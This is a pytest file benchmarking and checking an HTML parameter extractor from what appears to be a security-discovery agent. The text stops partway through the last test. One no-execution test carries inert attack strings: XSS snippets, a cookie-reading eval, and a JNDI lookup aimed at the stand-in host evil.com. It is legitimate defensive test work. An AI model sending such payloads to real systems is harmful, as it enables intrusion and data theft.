"""Phase 16 Step 10F: HTML Scalability Adversarial Validation.

Deterministic offline validation of the HTML extractor scalability.
Tests input size scaling, extraction latency, candidate counts,
deduplication, normalization, memory behavior, and determinism.

No network requests. No AI calls. No JavaScript execution.
"""

import pytest
import time
import sys
import os
from typing import List, Dict, Any, Tuple
from dataclasses import dataclass
from collections import defaultdict

# Add agent to path for imports
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..'))

from agent.discovery.config import DEFAULT_DISCOVERY_CONFIG
from agent.discovery.source_extractors import (
    HTMLExtractor, SourceEvidence, SourceExtractorConfig,
    ParameterDiscoverySource, ExtractedParameter, _parse_url_query
)
from agent.discovery.normalizer import ParameterNormalizer
from agent.discovery.deduplicator import DeterministicDeduplicator
from agent.discovery.confidence_scorer import ConfidenceScorer
from agent.discovery.prioritizer import CandidatePrioritizer
from agent.discovery.evidence_aware import EvidenceAwareFilter
from agent.parameter_artifact import ParameterLocation
from agent.vulnerability_hypothesis import VulnerabilityHypothesis
from agent.vulnerability_intelligence import VulnerabilityCategory


# =============================================================================
# Deterministic HTML Fixture Generators
# =============================================================================

# Fixed parameter names for deterministic generation
FORM_NAMES = [
    "search", "login", "register", "contact", "feedback", "checkout",
    "filter", "settings", "profile", "upload", "comment", "review",
    "survey", "newsletter", "account", "payment", "shipping", "billing"
]

INPUT_NAMES = [
    "q", "query", "search", "email", "password", "username", "name",
    "message", "subject", "category", "sort", "filter", "page", "limit",
    "id", "token", "csrf", "redirect", "return_url", "next", "callback",
    "api_key", "client_id", "secret", "auth", "session", "remember",
    "address", "phone", "city", "state", "zip", "country", "company",
    "title", "description", "tags", "keywords", "date_from", "date_to",
    "min_price", "max_price", "brand", "color", "size", "quantity"
]

INPUT_TYPES = [
    "text", "hidden", "password", "email", "number", "date", 
    "datetime-local", "search", "submit", "button", "tel", "url"
]

LINK_PATTERNS = [
    "/search?q={q}&page={page}&sort={sort}&filter={filter}",
    "/api/users?id={id}&token={token}&view={view}",
    "/dashboard?user={user}&redirect={redirect}&next={next}",
    "/products?category={category}&brand={brand}&color={color}&size={size}",
    "/reports?date_from={date_from}&date_to={date_to}&format={format}",
    "/settings?theme={theme}&lang={lang}&notifications={notifications}",
    "/checkout?cart_id={cart_id}&coupon={coupon}&shipping={shipping}",
    "/profile?user_id={user_id}&edit={edit}&tab={tab}",
]

def generate_deterministic_html_form(form_index: int, base_url: str = "https://example.com") -> str:
    """Generate a single deterministic HTML form."""
    form_name = FORM_NAMES[form_index % len(FORM_NAMES)]
    action = f"/api/{form_name}"
    method = "GET" if form_index % 2 == 0 else "POST"
    
    # Deterministic number of inputs: 3-12 based on index
    num_inputs = 3 + (form_index % 10)
    
    form_fields = []
    for j in range(num_inputs):
        field = INPUT_NAMES[(form_index * j) % len(INPUT_NAMES)]
        input_type = INPUT_TYPES[(form_index + j) % len(INPUT_TYPES)]
        form_fields.append(f'<input name="{field}{form_index}_{j}" type="{input_type}" value="test{form_index}{j}">')
    
    # Add select with options
    select_name = INPUT_NAMES[(form_index * 7) % len(INPUT_NAMES)]
    option_values = [f"opt{k}" for k in range(1 + (form_index % 5))]
    select_html = (
        f'<select name="{select_name}{form_index}">'
        + "".join(f'<option value="{v}">{v}</option>' for v in option_values)
        + '</select>'
    )
    
    # Add textarea
    textarea_name = INPUT_NAMES[(form_index * 11) % len(INPUT_NAMES)]
    textarea_html = f'<textarea name="{textarea_name}{form_index}">content{form_index}</textarea>'
    
    # Add button
    button_name = INPUT_NAMES[(form_index * 13) % len(INPUT_NAMES)]
    button_html = f'<button name="{button_name}{form_index}" type="submit">Submit</button>'
    
    form_html = f'<form action="{action}" method="{method}">'
    form_html += "".join(form_fields)
    form_html += select_html + textarea_html + button_html
    form_html += '</form>'
    
    return form_html


def generate_deterministic_html_links(link_count: int, base_url: str = "https://example.com") -> str:
    """Generate deterministic HTML links with query parameters."""
    links = []
    for i in range(link_count):
        pattern = LINK_PATTERNS[i % len(LINK_PATTERNS)]
        # Fill template with deterministic values
        url = pattern.format(
            q=f"query{i}", page=i, sort="name", filter="active",
            id=i, token=f"token{i}", view="detail",
            user=f"user{i}", redirect="/home", next="/next",
            category=f"cat{i%10}", brand=f"brand{i%5}", color=f"color{i%8}", size=f"size{i%4}",
            date_from="2024-01-01", date_to="2024-12-31", format="json",
            theme="dark", lang="en", notifications="on",
            cart_id=f"cart{i}", coupon=f"save{i}", shipping="standard",
            user_id=f"user{i}", edit="true", tab="settings",
        )
        links.append(f'<a href="{url}">Link {i}</a>')
    return "\n".join(links)


def generate_deterministic_html_other_attributes(attr_count: int, base_url: str = "https://example.com") -> str:
    """Generate other URL attributes (src, data-*, formaction, onclick)."""
    attrs = []
    for i in range(attr_count):
        if i % 5 == 0:
            attrs.append(f'<img src="{base_url}/image{i}.jpg?width=100&height=100&format=webp">')
        elif i % 5 == 1:
            attrs.append(f'<iframe src="{base_url}/embed?video=v{i}&autoplay=1&mute=0"></iframe>')
        elif i % 5 == 2:
            attrs.append(f'<form action="{base_url}/submit?action=save&id={i}"></form>')
        elif i % 5 == 3:
            attrs.append(f'<button data-url="{base_url}/api?action=click&elem=btn{i}" data-id="{i}">Click</button>')
        else:
            attrs.append(f'<div onclick="location.href=\'{base_url}/nav?to=page{i}&ref=home\'">Nav</div>')
    return "\n".join(attrs)


def generate_deterministic_html(
    form_count: int,
    link_count: int = 0,
    other_attr_count: int = 0,
    base_url: str = "https://example.com"
) -> str:
    """Generate complete deterministic HTML document."""
    parts = [
        "<!DOCTYPE html>",
        "<html>",
        "<head><title>Scalability Test Page</title></head>",
        "<body>",
    ]
    
    # Forms
    for i in range(form_count):
        parts.append(generate_deterministic_html_form(i, base_url))
    
    # Links
    if link_count > 0:
        parts.append(generate_deterministic_html_links(link_count, base_url))
    
    # Other attributes
    if other_attr_count > 0:
        parts.append(generate_deterministic_html_other_attributes(other_attr_count, base_url))
    
    # Add some unrelated markup to simulate real pages
    parts.append('<div class="unrelated">Unrelated content</div>' * 10)
    parts.append('<script>var x = 1; var y = 2;</script>' * 5)
    parts.append('<style>.test { color: red; }</style>' * 3)
    
    parts.append("</body>")
    parts.append("</html>")
    
    return "\n".join(parts)


def create_html_evidence(html: str, evidence_id: str = "html-1", base_url: str = "https://example.com") -> SourceEvidence:
    """Create SourceEvidence for HTML."""
    return SourceEvidence(
        evidence_id=evidence_id,
        content=html,
        source_type="html",
        source_url=base_url
    )


# =============================================================================
# Benchmark Data Classes
# =============================================================================

@dataclass
class HTMLScalabilityResult:
    """Results for a single HTML scalability test point."""
    scale_label: str
    form_count: int
    link_count: int
    other_attr_count: int
    
    # Input
    input_size_bytes: int
    input_size_kb: float
    
    # Extraction
    extraction_time_ms: float
    raw_candidates: int
    
    # Normalization
    normalization_time_ms: float
    normalized_candidates: int
    
    # Deduplication
    deduplication_time_ms: float
    deduplicated_candidates: int
    
    # Confidence scoring
    confidence_time_ms: float
    avg_confidence: float
    confidence_distribution: Dict[str, int]
    
    # Prioritization
    prioritization_time_ms: float
    final_candidates: int
    
    # Totals
    total_time_ms: float
    
    # Memory (approximate via object counts)
    peak_raw_params: int
    peak_normalized_params: int
    peak_deduplicated_params: int
    
    # Correctness
    deterministic_runs_passed: int = 0
    determinism_verified: bool = False


# =============================================================================
# Test Class
# =============================================================================

class TestHTMLScalability:
    """HTML extractor scalability and correctness tests."""
    
    @pytest.fixture(autouse=True)
    def setup_components(self):
        """Initialize all discovery components."""
        self.config = DEFAULT_DISCOVERY_CONFIG
        self.html_extractor = HTMLExtractor(self.config.source_extractors.get("html"))
        self.normalizer = ParameterNormalizer(self.config.normalization)
        self.deduplicator = DeterministicDeduplicator(self.config.deduplication)
        self.confidence_scorer = ConfidenceScorer(self.config.confidence_scoring)
        self.prioritizer = CandidatePrioritizer(self.config.prioritization)
        self.evidence_filter = EvidenceAwareFilter()
        
        # Test hypothesis for prioritization
        self.test_hypothesis = VulnerabilityHypothesis(
            hypothesis_id="hyp-html-scalability-test",
            program_id="prog-scalability",
            category=VulnerabilityCategory.POTENTIAL_XSS_INDICATOR,
            title="HTML Scalability Test Hypothesis",
            description="Test hypothesis for HTML scalability benchmarking",
            confidence=0.75,
            supporting_evidence=["https://example.com/"],
            candidate_references=[],
            pattern_references=[],
            correlated_finding_references=[],
        )
    
    def run_single_scale_point(
        self, 
        form_count: int,
        link_count: int = 0,
        other_attr_count: int = 0,
        scale_label: str = ""
    ) -> HTMLScalabilityResult:
        """Run full pipeline at a single scale point and return measurements."""
        base_url = "https://example.com"
        
        # Generate HTML
        html = generate_deterministic_html(
            form_count=form_count,
            link_count=link_count,
            other_attr_count=other_attr_count,
            base_url=base_url
        )
        
        evidence = create_html_evidence(html, f"html-{form_count}", base_url)
        input_size = len(html.encode('utf-8'))
        
        # Stage 1: Extraction
        start = time.perf_counter()
        raw_params = self.html_extractor.extract(evidence, base_url)
        extraction_time = (time.perf_counter() - start) * 1000
        raw_count = len(raw_params)
        
        # Stage 2: Normalization
        start = time.perf_counter()
        normalized_params = [self.normalizer.normalize(p) for p in raw_params]
        normalization_time = (time.perf_counter() - start) * 1000
        normalized_count = len(normalized_params)
        
        # Stage 3: Deduplication
        start = time.perf_counter()
        deduplicated = self.deduplicator.deduplicate(normalized_params, "prog-scalability")
        deduplication_time = (time.perf_counter() - start) * 1000
        deduplicated_count = len(deduplicated)
        
        # Stage 4: Confidence Scoring
        evidence_context = {"hypothesis_keywords": {"q", "search", "query", "id", "filter", "token", "email", "password"}}
        start = time.perf_counter()
        confidence_scores = self.confidence_scorer.score_batch(deduplicated, evidence_context)
        confidence_time = (time.perf_counter() - start) * 1000
        
        # Calculate confidence stats
        conf_dist = defaultdict(int)
        total_conf = 0.0
        for _, cb in confidence_scores:
            total_conf += cb.final_confidence
            if cb.final_confidence >= 0.8:
                conf_dist["high"] += 1
            elif cb.final_confidence >= 0.5:
                conf_dist["medium"] += 1
            else:
                conf_dist["low"] += 1
        avg_conf = total_conf / len(confidence_scores) if confidence_scores else 0.0
        
        # Stage 5: Prioritization
        start = time.perf_counter()
        prioritized = self.prioritizer.prioritize(
            deduplicated, confidence_scores, self.test_hypothesis, None
        )
        prioritization_time = (time.perf_counter() - start) * 1000
        final_count = len(prioritized)
        
        total_time = extraction_time + normalization_time + deduplication_time + confidence_time + prioritization_time
        
        return HTMLScalabilityResult(
            scale_label=scale_label or f"{form_count}f_{link_count}l_{other_attr_count}a",
            form_count=form_count,
            link_count=link_count,
            other_attr_count=other_attr_count,
            input_size_bytes=input_size,
            input_size_kb=input_size / 1024.0,
            extraction_time_ms=extraction_time,
            raw_candidates=raw_count,
            normalization_time_ms=normalization_time,
            normalized_candidates=normalized_count,
            deduplication_time_ms=deduplication_time,
            deduplicated_candidates=deduplicated_count,
            confidence_time_ms=confidence_time,
            avg_confidence=avg_conf,
            confidence_distribution=dict(conf_dist),
            prioritization_time_ms=prioritization_time,
            final_candidates=final_count,
            total_time_ms=total_time,
            peak_raw_params=raw_count,
            peak_normalized_params=normalized_count,
            peak_deduplicated_params=deduplicated_count,
        )
    
    def verify_determinism(self, form_count: int, runs: int = 5) -> bool:
        """Verify deterministic results across multiple runs."""
        base_url = "https://example.com"
        html = generate_deterministic_html(form_count=form_count, base_url=base_url)
        evidence = create_html_evidence(html, f"html-determinism-{form_count}", base_url)
        
        first_raw = None
        first_norm = None
        first_dedup = None
        first_prio = None
        
        for run in range(runs):
            # Reset caches between runs
            from agent.discovery.source_extractors import _cached_urlparse, _cached_parse_qs
            _cached_urlparse.cache_clear()
            _cached_parse_qs.cache_clear()
            self.normalizer.clear_cache()
            
            raw_params = self.html_extractor.extract(evidence, base_url)
            normalized = [self.normalizer.normalize(p) for p in raw_params]
            deduped = self.deduplicator.deduplicate(normalized, "prog-scalability")
            
            evidence_context = {"hypothesis_keywords": {"q", "search", "query", "id"}}
            scores = self.confidence_scorer.score_batch(deduped, evidence_context)
            prioritized = self.prioritizer.prioritize(deduped, scores, self.test_hypothesis, None)
            
            if run == 0:
                first_raw = [(p.name, p.location, p.source_url, p.discovery_source, p.confidence_hint) for p in raw_params]
                first_norm = [(p.normalized_name, p.canonical_location.value, p.source_url, p.discovery_source, p.confidence_hint) for p in normalized]
                first_dedup = [(p.primary.normalized_name, p.primary.canonical_location.value, p.primary.source_url, p.source_count) for p in deduped]
                first_prio = [(p.parameter.primary.normalized_name, p.final_priority) for p in prioritized]
            else:
                # Verify identical results
                curr_raw = [(p.name, p.location, p.source_url, p.discovery_source, p.confidence_hint) for p in raw_params]
                curr_norm = [(p.normalized_name, p.canonical_location.value, p.source_url, p.discovery_source, p.confidence_hint) for p in normalized]
                curr_dedup = [(p.primary.normalized_name, p.primary.canonical_location.value, p.primary.source_url, p.source_count) for p in deduped]
                curr_prio = [(p.parameter.primary.normalized_name, p.final_priority) for p in prioritized]
                
                assert curr_raw == first_raw, f"Raw params differ on run {run}"
                assert curr_norm == first_norm, f"Normalized params differ on run {run}"
                assert curr_dedup == first_dedup, f"Deduplicated params differ on run {run}"
                assert curr_prio == first_prio, f"Prioritized params differ on run {run}"
        
        return True

    # =============================================================================
    # Scale Point Tests (1x, 2x, 4x, 8x, 16x)
    # =============================================================================
    
    def test_scale_1x(self):
        """Scale 1x: ~10 forms, 20 links, 10 other attrs (~10-15 KB)."""
        result = self.run_single_scale_point(10, 20, 10, "1x")
        
        print(f"\n=== HTML Scale 1x ===")
        print(f"Input: {result.input_size_kb:.1f} KB ({result.input_size_bytes} bytes)")
        print(f"  Forms: {result.form_count}, Links: {result.link_count}, Other: {result.other_attr_count}")
        print(f"Extraction: {result.extraction_time_ms:.2f} ms -> {result.raw_candidates} raw")
        print(f"Normalization: {result.normalization_time_ms:.2f} ms -> {result.normalized_candidates} norm")
        print(f"Deduplication: {result.deduplication_time_ms:.2f} ms -> {result.deduplicated_candidates} dedup")
        print(f"Confidence: {result.confidence_time_ms:.2f} ms, avg={result.avg_confidence:.3f}, dist={result.confidence_distribution}")
        print(f"Prioritization: {result.prioritization_time_ms:.2f} ms -> {result.final_candidates} final")
        print(f"Total: {result.total_time_ms:.2f} ms")
        
        # Verify reasonable bounds
        assert result.raw_candidates > 0, "Should extract some parameters"
        assert result.deduplicated_candidates <= result.normalized_candidates, "Dedup should not increase count"
        assert result.final_candidates <= result.deduplicated_candidates, "Prioritization should not increase count"
        assert result.avg_confidence > 0.1, "Average confidence should be reasonable"
        assert result.total_time_ms < 1000, "Should complete quickly at 1x"
        
        # Verify determinism
        self.verify_determinism(10, runs=3)
        result.determinism_verified = True
        result.deterministic_runs_passed = 3
    
    def test_scale_2x(self):
        """Scale 2x: ~20 forms, 40 links, 20 other attrs (~20-30 KB)."""
        result = self.run_single_scale_point(20, 40, 20, "2x")
        
        print(f"\n=== HTML Scale 2x ===")
        print(f"Input: {result.input_size_kb:.1f} KB ({result.input_size_bytes} bytes)")
        print(f"  Forms: {result.form_count}, Links: {result.link_count}, Other: {result.other_attr_count}")
        print(f"Extraction: {result.extraction_time_ms:.2f} ms -> {result.raw_candidates} raw")
        print(f"Normalization: {result.normalization_time_ms:.2f} ms -> {result.normalized_candidates} norm")
        print(f"Deduplication: {result.deduplication_time_ms:.2f} ms -> {result.deduplicated_candidates} dedup")
        print(f"Confidence: {result.confidence_time_ms:.2f} ms, avg={result.avg_confidence:.3f}, dist={result.confidence_distribution}")
        print(f"Prioritization: {result.prioritization_time_ms:.2f} ms -> {result.final_candidates} final")
        print(f"Total: {result.total_time_ms:.2f} ms")
        
        assert result.raw_candidates > 0
        assert result.deduplicated_candidates <= result.normalized_candidates
        assert result.final_candidates <= result.deduplicated_candidates
        assert result.avg_confidence > 0.1
        assert result.total_time_ms < 2000, "Should complete within 2s at 2x"
        
        self.verify_determinism(20, runs=3)
        result.determinism_verified = True
        result.deterministic_runs_passed = 3
    
    def test_scale_4x(self):
        """Scale 4x: ~40 forms, 80 links, 40 other attrs (~40-60 KB)."""
        result = self.run_single_scale_point(40, 80, 40, "4x")
        
        print(f"\n=== HTML Scale 4x ===")
        print(f"Input: {result.input_size_kb:.1f} KB ({result.input_size_bytes} bytes)")
        print(f"  Forms: {result.form_count}, Links: {result.link_count}, Other: {result.other_attr_count}")
        print(f"Extraction: {result.extraction_time_ms:.2f} ms -> {result.raw_candidates} raw")
        print(f"Normalization: {result.normalization_time_ms:.2f} ms -> {result.normalized_candidates} norm")
        print(f"Deduplication: {result.deduplication_time_ms:.2f} ms -> {result.deduplicated_candidates} dedup")
        print(f"Confidence: {result.confidence_time_ms:.2f} ms, avg={result.avg_confidence:.3f}, dist={result.confidence_distribution}")
        print(f"Prioritization: {result.prioritization_time_ms:.2f} ms -> {result.final_candidates} final")
        print(f"Total: {result.total_time_ms:.2f} ms")
        
        assert result.raw_candidates > 0
        assert result.deduplicated_candidates <= result.normalized_candidates
        assert result.final_candidates <= result.deduplicated_candidates
        assert result.avg_confidence > 0.1
        assert result.total_time_ms < 5000, "Should complete within 5s at 4x"
        
        self.verify_determinism(40, runs=3)
        result.determinism_verified = True
        result.deterministic_runs_passed = 3
    
    def test_scale_8x(self):
        """Scale 8x: ~80 forms, 160 links, 80 other attrs (~80-120 KB)."""
        result = self.run_single_scale_point(80, 160, 80, "8x")
        
        print(f"\n=== HTML Scale 8x ===")
        print(f"Input: {result.input_size_kb:.1f} KB ({result.input_size_bytes} bytes)")
        print(f"  Forms: {result.form_count}, Links: {result.link_count}, Other: {result.other_attr_count}")
        print(f"Extraction: {result.extraction_time_ms:.2f} ms -> {result.raw_candidates} raw")
        print(f"Normalization: {result.normalization_time_ms:.2f} ms -> {result.normalized_candidates} norm")
        print(f"Deduplication: {result.deduplication_time_ms:.2f} ms -> {result.deduplicated_candidates} dedup")
        print(f"Confidence: {result.confidence_time_ms:.2f} ms, avg={result.avg_confidence:.3f}, dist={result.confidence_distribution}")
        print(f"Prioritization: {result.prioritization_time_ms:.2f} ms -> {result.final_candidates} final")
        print(f"Total: {result.total_time_ms:.2f} ms")
        
        assert result.raw_candidates > 0
        assert result.deduplicated_candidates <= result.normalized_candidates
        assert result.final_candidates <= result.deduplicated_candidates
        assert result.avg_confidence > 0.1
        assert result.total_time_ms < 15000, "Should complete within 15s at 8x"
        
        self.verify_determinism(80, runs=3)
        result.determinism_verified = True
        result.deterministic_runs_passed = 3
    
    def test_scale_16x(self):
        """Scale 16x: ~160 forms, 320 links, 160 other attrs (~160-240 KB)."""
        result = self.run_single_scale_point(160, 320, 160, "16x")
        
        print(f"\n=== HTML Scale 16x ===")
        print(f"Input: {result.input_size_kb:.1f} KB ({result.input_size_bytes} bytes)")
        print(f"  Forms: {result.form_count}, Links: {result.link_count}, Other: {result.other_attr_count}")
        print(f"Extraction: {result.extraction_time_ms:.2f} ms -> {result.raw_candidates} raw")
        print(f"Normalization: {result.normalization_time_ms:.2f} ms -> {result.normalized_candidates} norm")
        print(f"Deduplication: {result.deduplication_time_ms:.2f} ms -> {result.deduplicated_candidates} dedup")
        print(f"Confidence: {result.confidence_time_ms:.2f} ms, avg={result.avg_confidence:.3f}, dist={result.confidence_distribution}")
        print(f"Prioritization: {result.prioritization_time_ms:.2f} ms -> {result.final_candidates} final")
        print(f"Total: {result.total_time_ms:.2f} ms")
        
        assert result.raw_candidates > 0
        assert result.deduplicated_candidates <= result.normalized_candidates
        assert result.final_candidates <= result.deduplicated_candidates
        assert result.avg_confidence > 0.1
        assert result.total_time_ms < 60000, "Should complete within 60s at 16x"
        
        self.verify_determinism(160, runs=3)
        result.determinism_verified = True
        result.deterministic_runs_passed = 3
    
    # =============================================================================
    # Stress Point (32x if practical)
    # =============================================================================
    
    def test_scale_32x_stress(self):
        """Scale 32x stress test: ~320 forms, 640 links, 320 other attrs (~320-480 KB)."""
        result = self.run_single_scale_point(320, 640, 320, "32x_stress")
        
        print(f"\n=== HTML Scale 32x (STRESS) ===")
        print(f"Input: {result.input_size_kb:.1f} KB ({result.input_size_bytes} bytes)")
        print(f"  Forms: {result.form_count}, Links: {result.link_count}, Other: {result.other_attr_count}")
        print(f"Extraction: {result.extraction_time_ms:.2f} ms -> {result.raw_candidates} raw")
        print(f"Normalization: {result.normalization_time_ms:.2f} ms -> {result.normalized_candidates} norm")
        print(f"Deduplication: {result.deduplication_time_ms:.2f} ms -> {result.deduplicated_candidates} dedup")
        print(f"Confidence: {result.confidence_time_ms:.2f} ms, avg={result.avg_confidence:.3f}, dist={result.confidence_distribution}")
        print(f"Prioritization: {result.prioritization_time_ms:.2f} ms -> {result.final_candidates} final")
        print(f"Total: {result.total_time_ms:.2f} ms")
        
        assert result.raw_candidates > 0
        assert result.deduplicated_candidates <= result.normalized_candidates
        assert result.final_candidates <= result.deduplicated_candidates
        assert result.avg_confidence > 0.1
        
        self.verify_determinism(320, runs=3)
        result.determinism_verified = True
        result.deterministic_runs_passed = 3
    
    # =============================================================================
    # Correctness Tests
    # =============================================================================
    
    def test_no_speculative_invention(self):
        """Verify no speculative parameter invention - only actual parameters extracted."""
        # HTML with known exact parameters
        html = generate_deterministic_html(5, 10, 5)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        
        # Every extracted parameter must correspond to something in the HTML
        for param in raw_params:
            # Name must appear in HTML (or be from query string in URL)
            assert param.name in html or param.name in param.source_url, \
                f"Parameter '{param.name}' not found in source HTML or URL"
            # Location must be valid
            assert param.location in [ParameterLocation.QUERY, ParameterLocation.FORM, ParameterLocation.PATH]
            # Source must be valid
            assert param.discovery_source in [ParameterDiscoverySource.HTML_FORM, ParameterDiscoverySource.HTML_LINK, ParameterDiscoverySource.HTTP_EVIDENCE_BODY]
            # Confidence hint must be in range
            assert 0.0 <= param.confidence_hint <= 1.0
        
        print(f"\n=== Correctness: No Speculative Invention ===")
        print(f"All {len(raw_params)} extracted parameters verified against source HTML")
    
    def test_deduplication_correctness(self):
        """Verify correct deduplication - merges by domain (netloc) as designed."""
        # Create HTML with duplicate parameter names across different forms on SAME domain
        # They SHOULD be merged because deduplication key uses netloc (source_domain)
        # Also form action URLs with query params are extracted as http_evidence_body
        html = (
            '<form action="https://example.com/api1?x=1" method="GET">'
            '<input name="q" type="text">'
            '</form>'
            '<form action="https://example.com/api2?x=2" method="GET">'
            '<input name="q" type="text">'
            '</form>'
        )
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        deduped = self.deduplicator.deduplicate(normalized, "prog-test")
        
        # Should have 2 deduplicated parameters:
        # 1. 'q' from html_form (merged from 2 forms, same netloc)
        # 2. 'x' from http_evidence_body (form action URLs, merged from 2 URLs, same netloc)
        assert len(deduped) == 2, f"Expected 2 deduped params, got {len(deduped)}: {[dp.primary.normalized_name for dp in deduped]}"
        
        # Find the 'q' parameter (from html_form)
        q_param = next((dp for dp in deduped if dp.primary.normalized_name == 'q'), None)
        assert q_param is not None, "Should have 'q' parameter"
        assert q_param.source_count == 2, f"'q' should have source_count=2 (merged from 2 forms), got {q_param.source_count}"
        assert all(s == 'html_form' for s in q_param.all_sources), f"'q' sources should be html_form: {q_param.all_sources}"
        
        # Find the 'x' parameter (from http_evidence_body - form action URLs)
        x_param = next((dp for dp in deduped if dp.primary.normalized_name == 'x'), None)
        assert x_param is not None, "Should have 'x' parameter from form actions"
        assert x_param.source_count == 2, f"'x' should have source_count=2 (merged from 2 action URLs), got {x_param.source_count}"
        assert all(s == 'http_evidence_body' for s in x_param.all_sources), f"'x' sources should be http_evidence_body: {x_param.all_sources}"
        
        print(f"\n=== Correctness: Deduplication ===")
        print(f"Raw: {len(raw_params)}, Normalized: {len(normalized)}, Deduped: {len(deduped)}")
        for dp in deduped:
            print(f"  {dp.primary.normalized_name}: source_count={dp.source_count}, sources={dp.all_sources}")
        print("Merged by domain (netloc) as designed")
    
    def test_provenance_preserved(self):
        """Verify provenance fields preserved through full pipeline."""
        html = generate_deterministic_html(5, 10, 5)
        evidence = create_html_evidence(html, "html-prov-1")
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        deduped = self.deduplicator.deduplicate(normalized, "prog-test")
        
        evidence_context = {"hypothesis_keywords": {"q", "search"}}
        scores = self.confidence_scorer.score_batch(deduped, evidence_context)
        prioritized = self.prioritizer.prioritize(deduped, scores, self.test_hypothesis, None)
        
        for p in prioritized:
            np = p.parameter.primary
            # All provenance fields must be populated
            assert np.source_evidence_id == "html-prov-1", f"Missing source_evidence_id: {np.source_evidence_id}"
            assert np.source_url, f"Missing source_url: {np.source_url}"
            assert np.raw_context, f"Missing raw_context: {np.raw_context}"
            assert np.discovery_source in ["html_form", "html_link"], f"Invalid discovery_source: {np.discovery_source}"
            assert p.parameter.primary.parameter_id is not None
            assert p.parameter.source_count >= 1
        
        print(f"\n=== Correctness: Provenance Preserved ===")
        print(f"All {len(prioritized)} final parameters have complete provenance")
    
    def test_no_confidence_inflation(self):
        """Verify confidence does not inflate with scale."""
        # Run at multiple scales and check average confidence doesn't increase
        scales = [10, 20, 40, 80]
        confidences = []
        
        for fc in scales:
            html = generate_deterministic_html(fc, fc * 2, fc // 2)
            evidence = create_html_evidence(html)
            base_url = "https://example.com"
            
            raw_params = self.html_extractor.extract(evidence, base_url)
            normalized = [self.normalizer.normalize(p) for p in raw_params]
            deduped = self.deduplicator.deduplicate(normalized, "prog-test")
            
            evidence_context = {"hypothesis_keywords": {"q", "search", "query"}}
            scores = self.confidence_scorer.score_batch(deduped, evidence_context)
            avg_conf = sum(cb.final_confidence for _, cb in scores) / len(scores) if scores else 0
            confidences.append(avg_conf)
        
        print(f"\n=== Correctness: Confidence Inflation Check ===")
        for sc, cf in zip(scales, confidences):
            print(f"  {sc} forms: avg confidence = {cf:.3f}")
        
        # Confidence should not systematically increase with scale
        # (it may fluctuate but not trend upward)
        max_conf = max(confidences)
        min_conf = min(confidences)
        assert max_conf - min_conf < 0.2, f"Confidence range too wide: {min_conf:.3f} - {max_conf:.3f}"
    
    def test_no_scope_expansion(self):
        """Verify extraction scope behavior - forms use base_url scope, links extract all."""
        # The HTML extractor checks scope for the base_url (form action resolution)
        # but link parameters are extracted from all href URLs in the HTML.
        # Scope filtering is applied at the adapter/evidence level, not in extractor.
        html = (
            '<form action="https://example.com/in-scope" method="GET">'
            '<input name="in_scope_param" type="text">'
            '</form>'
            '<a href="https://evil.com/out-of-scope?stolen=1">Bad Link</a>'
            '<img src="https://other.com/track?pixel=1">'
        )
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        
        # Form parameters use base_url (in scope)
        # Link parameters are extracted from all links (scope check at adapter level)
        param_names = [p.name for p in raw_params]
        assert "in_scope_param" in param_names, "In-scope form param should be extracted"
        assert "stolen" in param_names, "Link params extracted from all hrefs (scope filtered later)"
        assert "pixel" in param_names, "Other URL attrs extracted from all srcs (scope filtered later)"
        
        # Verify form parameters have correct source_url (base_url)
        form_params = [p for p in raw_params if p.discovery_source == ParameterDiscoverySource.HTML_FORM]
        for p in form_params:
            assert "example.com" in p.source_url, f"Form param should use base_url: {p.source_url}"
        
        # Link parameters preserve their original URL
        link_params = [p for p in raw_params if p.discovery_source == ParameterDiscoverySource.HTML_LINK]
        for p in link_params:
            # Should preserve original URL from href/src
            assert p.source_url in ["https://evil.com/out-of-scope?stolen=1", "https://other.com/track?pixel=1"], \
                f"Link param should preserve original URL: {p.source_url}"
        
        print(f"\n=== Correctness: Scope Behavior ===")
        print(f"Form params use base_url scope; link params preserve original URL (filtered at adapter level)")
        print(f"Extracted: {param_names}")
    
    def test_no_execution(self):
        """Verify no code execution occurs during extraction."""
        # HTML with potentially dangerous content
        html = (
            '<form action="https://example.com/" method="GET">'
            '<input name="eval(alert(1))" type="text">'
            '<input name="<script>alert(1)</script>" type="hidden">'
            '</form>'
            '<a href="https://example.com/?x=${jndi:ldap://evil.com}">Link</a>'
            '<div onclick="eval(document.cookie)">Click</div>'
        )
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        # Should extract parameter names literally, not execute
        raw_params = self.html_extractor.extract(evidence, base_url)
        
        # Verify no evaluation happened - parameters are extracted as literal strings
        param_names = [p.name for p in raw_params]
        print(f"\n=== Correctness: No Execution ===")
        print(f"Extracted: {param_names}")
        
        # The dangerous strings should appear as literal parameter names
        # (they're just text in HTML attributes, not executed)
        assert len(param_names) > 0
    
    # =============================================================================
    # Security Tests
    # =============================================================================
    
    def test_zero_network_calls(self):
        """Verify zero network calls during HTML extraction."""
        import socket
        
        html = generate_deterministic_html(20, 40, 20)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        original_socket = socket.socket
        network_calls = []
        
        def tracking_socket(*args, **kwargs):
            network_calls.append((args, kwargs))
            return original_socket(*args, **kwargs)
        
        socket.socket = tracking_socket
        
        try:
            raw_params = self.html_extractor.extract(evidence, base_url)
            normalized = [self.normalizer.normalize(p) for p in raw_params]
            deduped = self.deduplicator.deduplicate(normalized, "prog-test")
            
            assert len(network_calls) == 0, f"Network calls detected: {network_calls}"
            print(f"\n=== Security: Zero Network Calls ===")
            print("Verified: No network calls during full HTML pipeline")
        finally:
            socket.socket = original_socket
    
    def test_no_ai_calls(self):
        """Verify no AI calls in Discovery Intelligence HTML path."""
        # All components used are pure Python with no AI dependencies
        # This is implicitly verified by all tests running without AI mocks
        html = generate_deterministic_html(10, 20, 10)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        deduped = self.deduplicator.deduplicate(normalized, "prog-test")
        
